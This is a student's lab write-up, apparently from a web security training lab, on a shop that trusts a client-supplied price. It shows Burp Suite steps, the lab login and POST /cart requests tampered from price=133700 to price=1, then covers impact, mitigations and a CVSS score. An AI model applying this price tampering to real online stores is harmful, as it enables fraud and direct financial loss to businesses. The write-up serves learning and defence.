# Excessive Trust in Client-Side Controls

**Name:** Siddharth R  
**Roll:** 23BCS10076  

![alt text](image.png)

## Description

The application contains a business logic vulnerability due to excessive trust in client-side controls. Critical pricing information is supplied by the client and is not properly validated by the server before processing purchases.

When products are added to the shopping cart, the application includes the product price as a client-controlled parameter. Because the server trusts this value, an attacker can manipulate the price before checkout and purchase items at an arbitrary cost.

In this lab, the vulnerability is exploited to reduce the price of the "Lightweight l33t leather jacket" to an amount within the attacker's available store credit and successfully complete the purchase.

---

## Steps to Exploit

1. Log in using the provided credentials:

```text
Username: wiener
Password: peter
```

2. Browse the store and locate the product:

```text
Lightweight l33t leather jacket
```

3. Attempt to purchase the item.
4. Observe that the purchase fails because the account balance is insufficient.
5. Intercept the shopping cart request using Burp Suite.
6. Locate the request:

```http
POST /cart
```

7. Send the request to Burp Repeater.
8. Observe that the request contains a client-controlled price parameter.

Example:

```http
POST /cart HTTP/1.1

productId=1
price=133700
quantity=1
```

9. Modify the value of the price parameter to a lower amount.

Example:

```http
price=1
```

10. Send the modified request.
11. Refresh the shopping cart.
12. Observe that the product price reflects the manipulated value.
13. Proceed to checkout.
14. Complete the purchase using available store credit.
15. The lab is solved successfully.

---

## Proof of Concept

### Original Request

```http
POST /cart HTTP/1.1

productId=1
price=133700
quantity=1
```

### Modified Request

```http
POST /cart HTTP/1.1

productId=1
price=1
quantity=1
```

### Cart Result

```text
Lightweight l33t leather jacket
Price: $1
```

### Result

```text
Purchase completed successfully.
```

The server accepts the attacker-supplied price without validation.

---

## Impact

- Unauthorized modification of product pricing.
- Financial losses for the business.
- Abuse of purchasing workflows.
- Circumvention of payment controls.
- Manipulation of business logic.
- Potential fraud and revenue loss.

---

## Mitigation / Remediation

1. Never trust client-supplied pricing information.
2. Calculate prices exclusively on the server side.
3. Validate all transaction-related parameters before processing.
4. Store authoritative pricing information in a secure backend database.
5. Implement integrity checks for critical purchase workflows.
6. Perform server-side verification during checkout.
7. Conduct regular business logic security assessments.

---

## CVSS Score

**CVSS v3.1 Score: 6.5 (Medium)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple parameter modification)

**Privileges Required:** Low (Requires a normal authenticated account)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application)

**Confidentiality Impact:** None (No data disclosure involved)

**Integrity Impact:** High (Unauthorized modification of pricing and purchases)

**Availability Impact:** None (No service disruption observed)

---

## Conclusion

The application places excessive trust in client-side controls by allowing the client to specify product pricing. Because the server fails to validate this information, attackers can manipulate purchase prices and acquire products for unintended amounts. All pricing and transaction logic should be enforced exclusively on the server side to prevent exploitation.
